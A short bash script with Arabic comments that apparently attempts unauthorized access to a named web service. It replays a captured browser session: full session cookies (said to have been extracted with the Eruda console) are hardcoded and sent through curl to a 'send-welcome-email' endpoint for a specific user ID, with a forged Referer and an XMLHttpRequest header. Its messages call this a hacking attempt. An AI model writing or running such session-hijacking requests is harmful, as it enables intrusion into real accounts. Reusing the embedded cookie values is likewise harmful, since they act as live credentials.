#!/bin/bash

# 1. الرابط الذي استخرجته أنت من المتصفح
URL="https://app.orgmeter.com/company/user/36846/send-welcome-email?timestamp=$(date +%s%3N)"

# 2. الكوكيز الكاملة التي قمت بفصلها من Eruda
COOKIE="mf_user=e636f24732e2efd973918fc6ec0c63d9|; AWSALB=gw1A/HlX1FD2CGDCTW4Na6GwRguUB6qp/o9U6Q4Ve0foqg2p+vU502ITvf7BaC0a/FDuemYzmo6/qgi/Qd+O95K6K7KNRKdJVGK1ES4oPVZscel0SFn9+0dwjh7A; AWSALBCORS=gw1A/HlX1FD2CGDCTW4Na6GwRguUB6qp/o9U6Q4Ve0foqg2p+vU502ITvf7BaC0a/FDuemYzmo6/qgi/Qd+O95K6K7KNRKdJVGK1ES4oPVZscel0SFn9+0dwjh7A; mf_16a42633-4070-4f27-b585-03a0a56aa628=a784781c208c2920735cc0e141a435cc|04261591a83ca25bb85d90834e341859cabd0c0a.-1304411383.1777173195794$0426313442a75485834229c16886eb0a4ec1b3e0.-3970592344.1777173211638$04264776739342159b85ede351f676735ed383dd.157661405.1777173227778$04260770fbd72b393e77d0e97ed4f1037619e8fd.2552711783.1777173247973$04264514e026c22117f9b6630e029b7b2cca8ead.2552711783.1777173405518$042612946e553629a3c96e5178cb9ce1fd96883a.2552711783.1777173672198|1777174151952|12451436195_3759847287.-2373298648_-4338523846.-505296440_-2332213138.-1106367012_1507524.-4246992232_1624108091.-690716916_1685179702|60||1777173245372||1|19.12|55.73824|0"

echo "[*] محاولة الاختراق باستخدام الجلسة الكاملة..."

# تنفيذ الطلب
curl -i -X GET "$URL" \
     -H "Cookie: $COOKIE" \
     -H "X-Requested-With: XMLHttpRequest" \
     -H "User-Agent: Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Mobile Safari/537.36" \
     -H "Referer: https://app.orgmeter.com/company/users"

echo -e "\n\n[*] انتهت المحاولة.. افحص النتيجة أعلاه!"
